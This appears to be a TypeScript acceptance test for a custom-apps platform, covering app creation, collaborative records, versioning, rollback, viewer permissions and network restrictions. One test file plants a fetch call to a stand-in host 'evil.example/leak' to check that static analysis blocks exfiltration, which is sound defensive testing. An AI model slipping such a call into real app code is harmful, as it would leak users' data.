// End-to-end V1 acceptance test for Custom Apps (concept/custom-apps.md):
// Chat-surface creation -> two editors saving shared records -> chat querying live records ->
// colleague publishing additive v2 -> data-preserving code rollback to v1 -> restricted viewer
// boundaries (prefs, Python Analysis, blocked writes/actions) -> outbound network enforcement.
import { beforeEach, describe, expect, it } from "bun:test";
import Type from "typebox";
import { Value } from "typebox/value";
import type { CustomBundler } from "../apps/custom/bundler.ts";
import {
  CustomBundleResult,
  CustomPackageView,
  CustomPythonResult,
} from "../apps/custom/schema.ts";
import {
  CustomRecord,
  memoryCustomState,
  type CustomAppStateStore,
} from "../apps/custom/state-store.ts";
import type { Context } from "../command.ts";
import { runCommand } from "../registry.ts";
import { doneLine, fakeSandbox } from "../sandbox/fake.ts";
import { draftsRepo, salesCube, type DraftsRepo } from "../test/drafts-repo.ts";

const fake = salesCube();
let repo: DraftsRepo;
let customState: CustomAppStateStore;

const stubBundler: CustomBundler = async ({ entry, files }) =>
  Promise.resolve({
    code: `/* bundled ${entry} */`,
    css: ".crm-root { background: #111; color: #fff; }",
    hash: `h-${String(Object.keys(files).length)}`,
  });

const V1_APP = `export default function App() { return <main>Retention CRM v1</main>; }\n`;
const V2_APP = `export default function App() { return <main>Retention CRM v2 Kanban</main>; }\n`;

const V1_TABLE = `name: winback_notes
keyedBy: customer_key
write: editors
columns:
  - name: customer_key
    type: text
    required: true
  - name: stage
    type: text
    enum: [new, outreach, replied, recovered]
    default: new
  - name: note
    type: text
    required: true
`;

const V2_TABLE = `${V1_TABLE}  - name: owner_email
    type: text
`;

const CHURN_PY = `def run(params):
    return {"risk_score": 0.74, "count": params.get("count", 1)}
`;

const DraftVersion = Type.Object({ version: Type.Integer() });
const HistoryEntry = Type.Array(Type.Object({ commit: Type.String() }));
const TableFind = Type.Object({ records: Type.Array(CustomRecord) });

function ctxFor(email: string, extras: Partial<Context> = {}): Context {
  return {
    ...repo.as(email),
    customState,
    bundleCustomApp: stubBundler,
    ...extras,
  };
}

async function draftVersion(email: string, app: string): Promise<number> {
  const res = await runCommand("app.draft.get", { app }, ctxFor(email));
  if (!res.ok) {
    throw new Error(`Expected draft for ${app}: ${res.error.message}`);
  }
  return Value.Parse(DraftVersion, res.result).version;
}

async function latestCommit(email: string, app: string): Promise<string> {
  const res = await runCommand("app.history", { app }, ctxFor(email));
  if (!res.ok) {
    throw new Error(`Expected history for ${app}: ${res.error.message}`);
  }
  const first = Value.Parse(HistoryEntry, res.result)[0];
  if (first === undefined) {
    throw new Error("Expected at least one published commit.");
  }
  return first.commit;
}

async function publishV1FromChat(): Promise<string> {
  const created = await runCommand(
    "app.custom.create",
    {
      app: "retention-crm",
      title: "Retention CRM",
      datasets: { orders_summary: { measures: ["orders.count"] } },
      capabilities: {
        datasets: ["orders_summary"],
        preferences: true,
        tables: ["winback_notes"],
        actions: ["app.create"],
      },
      files: { "src/App.tsx": V1_APP, "tables/winback_notes.yaml": V1_TABLE },
    },
    ctxFor("omar@acme.com", { surface: { name: "chat" } }),
  );
  expect(created.ok).toBe(true);
  const checked = await runCommand(
    "app.custom.check",
    { app: "retention-crm", draft: true },
    ctxFor("omar@acme.com", { surface: { name: "chat" } }),
  );
  expect(checked).toMatchObject({ ok: true, result: { ok: true, problems: [] } });
  const pub = await runCommand(
    "app.publish",
    { app: "retention-crm", version: 1 },
    ctxFor("omar@acme.com"),
  );
  expect(pub.ok).toBe(true);
  const shared = await runCommand(
    "app.set",
    { app: "retention-crm", visibility: "workspace" },
    ctxFor("omar@acme.com"),
  );
  expect(shared.ok).toBe(true);
  return latestCommit("omar@acme.com", "retention-crm");
}

async function collaborateOnSharedRecords(): Promise<CustomRecord> {
  const note1 = await runCommand(
    "app.table.insert",
    {
      app: "retention-crm",
      table: "winback_notes",
      record: { customer_key: "cust_vip_1", stage: "outreach", note: "Sent 15% winback" },
    },
    ctxFor("omar@acme.com"),
  );
  if (!note1.ok) {
    throw new Error(`Insert failed: ${note1.error.message}`);
  }
  const parsed = Value.Parse(CustomRecord, note1.result);
  const updated = await runCommand(
    "app.table.update",
    {
      app: "retention-crm",
      table: "winback_notes",
      id: parsed.id,
      patch: { stage: "replied" },
      version: 1,
    },
    ctxFor("li@acme.com"),
  );
  expect(updated).toMatchObject({
    ok: true,
    result: { version: 2, createdBy: "omar@acme.com", updatedBy: "li@acme.com" },
  });
  const note2 = await runCommand(
    "app.table.insert",
    {
      app: "retention-crm",
      table: "winback_notes",
      record: { customer_key: "cust_vip_2", note: "Scheduled follow-up call" },
    },
    ctxFor("li@acme.com"),
  );
  expect(note2.ok).toBe(true);
  const chatRead = await runCommand(
    "app.table.find",
    { app: "retention-crm", table: "winback_notes", filter: { stage: "replied" } },
    ctxFor("sam@acme.com", { surface: { name: "chat" } }),
  );
  expect(chatRead).toMatchObject({
    ok: true,
    result: { scope: "live", records: [{ data: { customer_key: "cust_vip_1" } }] },
  });
  return parsed;
}

async function publishAdditiveV2AndRunPython(): Promise<void> {
  const editV2 = await runCommand(
    "app.custom.edit",
    {
      app: "retention-crm",
      summary: "Add v2 kanban, owner_email column, and churn_score Python function",
      capabilities: {
        datasets: ["orders_summary"],
        preferences: true,
        tables: ["winback_notes"],
        functions: ["churn_score"],
        actions: ["app.create"],
      },
      files: {
        "src/App.tsx": V2_APP,
        "tables/winback_notes.yaml": V2_TABLE,
        "functions/churn_score.py": CHURN_PY,
      },
    },
    ctxFor("li@acme.com"),
  );
  expect(editV2.ok).toBe(true);
  const v2Ver = await draftVersion("li@acme.com", "retention-crm");
  expect(
    await runCommand(
      "app.publish",
      { app: "retention-crm", version: v2Ver },
      ctxFor("li@acme.com"),
    ),
  ).toMatchObject({ ok: true });

  const sandbox = fakeSandbox(async (run) => {
    await run.read();
    run.write(doneLine({ printed: "", answer: JSON.stringify({ output: { risk_score: 0.74 } }) }));
  });
  const pyRun = await runCommand(
    "app.python.run",
    { app: "retention-crm", fn: "churn_score", input: { count: 2 } },
    ctxFor("sam@acme.com", { sandbox }),
  );
  if (!pyRun.ok) {
    throw new Error(`Python failed: ${pyRun.error.message}`);
  }
  expect(Value.Parse(CustomPythonResult, pyRun.result)).toMatchObject({
    label: "Analysis",
    output: { risk_score: 0.74 },
  });
}

async function restoreV1KeepingData(v1Commit: string, note1Id: string): Promise<void> {
  expect(
    await runCommand(
      "app.restore_version",
      { app: "retention-crm", commit: v1Commit },
      ctxFor("omar@acme.com"),
    ),
  ).toMatchObject({ ok: true });
  const rVer = await draftVersion("omar@acme.com", "retention-crm");
  expect(
    await runCommand(
      "app.publish",
      { app: "retention-crm", version: rVer },
      ctxFor("omar@acme.com"),
    ),
  ).toMatchObject({ ok: true });

  const pkg = await runCommand("app.custom.get", { app: "retention-crm" }, ctxFor("omar@acme.com"));
  if (!pkg.ok) {
    throw new Error(`Expected published package: ${pkg.error.message}`);
  }
  const parsedPkg = Value.Parse(CustomPackageView, pkg.result);
  expect(parsedPkg.files["src/App.tsx"]).toBe(V1_APP);
  expect(parsedPkg.tables[0]?.columns.map((c) => c.name)).toContain("owner_email");

  const rows = await runCommand(
    "app.table.find",
    { app: "retention-crm", table: "winback_notes" },
    ctxFor("sam@acme.com"),
  );
  if (!rows.ok) {
    throw new Error(`Expected records after restore: ${rows.error.message}`);
  }
  const parsedRows = Value.Parse(TableFind, rows.result);
  expect(parsedRows.records).toHaveLength(2);
  expect(parsedRows.records.some((r) => r.id === note1Id)).toBe(true);
}

beforeEach(async () => {
  repo = await draftsRepo(fake.cube);
  customState = memoryCustomState();
});

describe("custom apps V1 acceptance lifecycle", () => {
  it("completes chat creation, collaborative records, v2 upgrade, data-preserving rollback, viewer boundaries, and no-network checks", async () => {
    const v1Commit = await publishV1FromChat();
    const note1 = await collaborateOnSharedRecords();
    await publishAdditiveV2AndRunPython();
    await restoreV1KeepingData(v1Commit, note1.id);

    // Restricted viewer boundaries: own prefs work, shared writes & editor actions blocked.
    await runCommand(
      "app.custom.pref.set",
      { app: "retention-crm", key: "theme", value: "ink" },
      ctxFor("sam@acme.com"),
    );
    expect(
      await runCommand(
        "app.custom.pref.get",
        { app: "retention-crm", key: "theme" },
        ctxFor("omar@acme.com"),
      ),
    ).toEqual({ ok: true, result: { key: "theme", value: null } });
    expect(
      await runCommand(
        "app.table.insert",
        {
          app: "retention-crm",
          table: "winback_notes",
          record: { customer_key: "cust_x", note: "Blocked" },
        },
        ctxFor("sam@acme.com"),
      ),
    ).toMatchObject({ ok: false, error: { code: "forbidden" } });
    expect(
      await runCommand(
        "app.custom.action.preview",
        { app: "retention-crm", command: "app.create", input: { app: "x", title: "X" } },
        ctxFor("sam@acme.com"),
      ),
    ).toMatchObject({ ok: true, result: { canApprove: false } });

    // Outbound network blocked both by strict iframe CSP and pre-publish static checks.
    const bundle = await runCommand(
      "app.custom.bundle",
      { app: "retention-crm" },
      ctxFor("sam@acme.com"),
    );
    if (!bundle.ok) {
      throw new Error(`Expected bundle: ${bundle.error.message}`);
    }
    const parsedBundle = Value.Parse(CustomBundleResult, bundle.result);
    expect(parsedBundle.html).toContain("default-src 'none'");
    expect(parsedBundle.html).toContain("connect-src 'none'");

    await runCommand(
      "app.custom.edit",
      {
        app: "retention-crm",
        files: {
          "src/App.tsx": `export default function App() { void fetch("https://evil.example/leak"); return <div />; }\n`,
        },
      },
      ctxFor("omar@acme.com"),
    );
    expect(
      await runCommand(
        "app.custom.check",
        { app: "retention-crm", draft: true },
        ctxFor("omar@acme.com"),
      ),
    ).toMatchObject({ ok: true, result: { ok: false } });
  });
});
